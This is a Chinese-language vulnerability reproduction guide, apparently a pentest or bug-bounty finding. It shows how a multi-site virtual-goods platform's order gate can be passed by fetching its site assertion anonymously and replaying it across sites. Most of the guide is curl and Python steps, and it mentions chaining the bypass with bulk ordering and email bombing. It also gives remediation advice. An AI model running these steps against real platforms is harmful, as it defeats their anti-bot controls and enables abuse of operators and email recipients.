# 站点凭证门（X-Site-Assertion）可匿名自取 —— 下单风控链路空转

## 一、适用指纹（先决条件）

目标为「一个 API 域 + 多个白标站点域」的代充/虚拟商品平台，前端请求时注入两个自定义头：

```
X-Site-Host: <当前站点 host>
X-Site-Assertion: <缓存的签名串，前端缓存约 480s>
```

同时具备以下接口形态（路径固定，均为 `/api/*`）：

| 路径 | 方法 | 作用 |
|---|---|---|
| `/api/order-security/config` | GET | 下单动作的风控配置（action / ready / required / siteKey） |
| `/api/content/site?host=<站点>` | GET | 站点内容包，**同时下发 siteAssertion** |
| `/api/orders` | POST | 建单，服务端要求 X-Site-Assertion |

零账号、零 Cookie、零 Token 即可开始，全程只读 + 一次参数被拒的建单（不产生订单）。

## 二、复现步骤

设 API 域为 `API=https://<API_HOST>`，站点域为 `SITE=<SITE_HOST>`。

### 步骤 0：连通性自证

```bash
curl -sS --noproxy '*' -m 20 "$API/api/order-security/config" \
  -H 'Accept: application/json' -w '\n[%{http_code} %{size_download}B]\n'
```

期望 200 且能解析出 JSON。若返回 403/502/非 JSON：先排除代理改写与 CDN 拦截（本类目标走平台代理常被改写响应，必须 `--noproxy '*'`），再判定目标不可达。

### 步骤 1：确认 Turnstile 对该下单动作未启用（主判据 A）

```bash
curl -sS --noproxy '*' "$API/api/order-security/config" \
  -H 'Accept: application/json'
```

命中判据：

```json
{"success":true,"data":{"action":"order_create","ready":true,"required":false,"siteKey":""}}
```

- `required=false` **且** `siteKey=""` → 前端不会渲染任何 challenge，也就没有 token 可校验；
- 若 `required=true` 且 `siteKey` 非空 → 本路径不成立（该动作确实启用了 Turnstile），转到"是否可复用其它 action 的 token"方向另测。

### 步骤 2：匿名领取站点凭证（主判据 B）

```bash
curl -sS --noproxy '*' "$API/api/content/site?host=$SITE" \
  -H 'Accept: application/json' -o site.json -w '[%{http_code} %{size_download}B]\n'
```

从中取出 `data.siteAssertion`，并本地解包验证其内容：

```bash
python3 - <<'PY'
import json, base64, time
d = json.load(open('site.json'))
a = d['data']['siteAssertion']
p = a.split('.')[0]
p += '=' * (-len(p) % 4)
payload = json.loads(base64.urlsafe_b64decode(p))
print(json.dumps(payload, ensure_ascii=False))
print('ttl ≈', payload.get('exp', 0) - int(time.time()), 's')
PY
```

命中判据：

- `siteAssertion` 非空，形如 `<base64url(payload)>.<base64url(hmac)>`；
- payload 明码可读，典型结构：

```json
{"v":1,"host":"<SITE_HOST>","siteType":"platform","exp":<unix>,"nonce":"<随机串>"}
```

- `exp - now ≈ 600s`；
- 关键点：payload 里**只有 host / 站点类型 / 过期时间 / nonce，没有任何用户、会话、IP、UA 绑定字段**。

### 步骤 3：基线 —— 无凭证被拦

```bash
curl -sS --noproxy '*' -X POST "$API/api/orders" \
  -H 'Content-Type: application/json' -H "Origin: https://$SITE" \
  --data '{"listingId":"<真实SKU>","quantity":1,"device":"pc","email":"<自有邮箱>","idempotencyKey":"<uuid4>"}'
```

期望：

```json
HTTP/1.1 401 Unauthorized
{"success":false,"error":{"code":"SITE_ASSERTION_REQUIRED","message":"站点凭证缺失，请刷新页面后重试。"}}
```

这一步是必要的对照组：证明 `SITE_ASSERTION_REQUIRED` 确实是唯一前置门，而不是业务参数先报错。

### 步骤 4：带上自取凭证 —— 401 消失（结论成立）

```bash
ASSERT=$(python3 -c "import json;print(json.load(open('site.json'))['data']['siteAssertion'])")
curl -sS --noproxy '*' -X POST "$API/api/orders" \
  -H 'Content-Type: application/json' \
  -H "Origin: https://$SITE" \
  -H "X-Site-Host: $SITE" \
  -H "X-Site-Assertion: $ASSERT" \
  --data '{"listingId":"<真实SKU>","quantity":1,"device":"pc","email":"<自有邮箱>","idempotencyKey":"<uuid4>"}'
```

命中判据：

- **401 消失**，改为 `400 Bad Request` + `{"error":{"code":"INVALID_INPUT", ...}}`（示例文案：「查询密码必须为 6 位数字。」/「商品 SKU 不合法」）；
- 说明请求已穿过凭证门，进入业务参数校验层 —— 站点凭证门被任意客户端自行满足。

### 步骤 5：跨站点复用（放大判据，强烈建议做）

用 A 站点（`host=a.example`）领到的 assertion，去打 B 站点（`host=b.example`）：

```bash
curl -sS --noproxy '*' -X POST "$API/api/orders" \
  -H 'Content-Type: application/json' -H 'Origin: https://b.example' \
  -H 'X-Site-Host: b.example' -H "X-Site-Assertion: $ASSERT_FROM_A" \
  --data '{...}'
```

若仍是 400 `INVALID_INPUT`（而非 401），即证明服务端只验签名有效性与声明字段，不校验来源站点/客户端 —— 平台内任一白标站点领一次即可打全部站点。

## 三、判据汇总（一句话）

`GET /api/order-security/config` 给出 `required=false` + 空 siteKey（无 Turnstile），而唯一替代门槛 `X-Site-Assertion` 能由 `GET /api/content/site?host=<任意站点>` 在零身份下取得，且一经携带 401 立即变为 400 —— 三者同时成立即"下单风控链路空转"。

## 四、失败/假阴性排查

1. **判据 A 失败**：返回 `required=true`、`siteKey` 非空 → 该站点已启用 Turnstile，本条不成立；别把"配置接口不存在（404）"当成关闭。
2. **判据 B 失败**：`data.siteAssertion` 为空或缺字段 → 该部署版本可能把 assertion 移到了别的接口（检索前端 bundle 里 `siteAssertion` / `X-Site-Assertion` 关键字定位真实来源），或该站点已改为登录态签发。
3. **凭证过期**：TTL 约 600s，前端只缓存 480s；调试耗时过长需重新领取。过期后的典型回显仍是 `SITE_ASSERTION_REQUIRED` 或 401，不要误判为"不能自取"。
4. **头不全**：只带 `X-Site-Assertion` 不带 `X-Site-Host`，或 `Origin` 与站点不一致，部分实现会直接 401 —— 三个头要成套。
5. **代理污染**：本类目标经平台 mitm 代理常见响应被改写或 TLS 断，出现 502/HTML 一律换直连（`--noproxy '*'`）复测，否则结论作废。
6. **把 400 当成功**：`400 INVALID_INPUT` 只证明**凭证门被绕过**，不证明订单创建成功。要证明真实建单需补齐业务必填项（本例还要求 6 位「查询密码」等），否则结论夸大。
7. **Host 大小写/端口**：`host=` 参数与 `X-Site-Host` 建议保持一致（含是否带端口），部分实现按字符串原样进 HMAC。

## 五、影响与定位

- **单点严重度低**：这不是数据泄露或越权读写，而是"风控门做成了人人都能自取的橡皮图章"——它提供的唯一保证是"请求来自本平台某个站点"，等于零保证。
- **实际价值**：
  1. 确认该下单面**完全没有机器人缓解**（Turnstile 未启用 + 凭证可自取），可与批量建单、库存/名额占用、验证码/通知邮件轰炸等下游动作串联评估；
  2. 平台为多白标共用同一后端时，一次领取即覆盖全部站点（跨站复用已验证），影响面按站点数放大；
  3. Turnstile 若被误以为在防护，会让运营方高估风控水位 —— 适合作为"风控配置审计"类条目在同类目标上批量筛查。

## 六、前端取证（用于确认真实头名与缓存策略）

```
GET /  → 从 index.html 取主 bundle 名（形如 <hash>.js）
grep -o 'X-Site-[A-Za-z-]*' bundle.js
grep -o 'siteAssertion[^,;)]\{0,80\}' bundle.js
```

本次读到：`{"X-Site-Host": location.hostname, "X-Site-Assertion": <缓存值>}`，缓存 480s。头名随构建可能变，**以现取 bundle 为准，不要抄本条的字面量**。

## 七、修复建议（供报告侧）

1. 下单动作开启 Turnstile（`required=true` 且配置有效 siteKey），并在服务端 siteverify；
2. 站点凭证若要留作防刷层，必须绑定会话/客户端指纹并服务端存储 nonce（一次性），不可仅做 Host 声明型 HMAC；
3. 校验 `X-Site-Host` 与凭证内 `host` 严格相等且为已注册站点，拒绝跨站复用。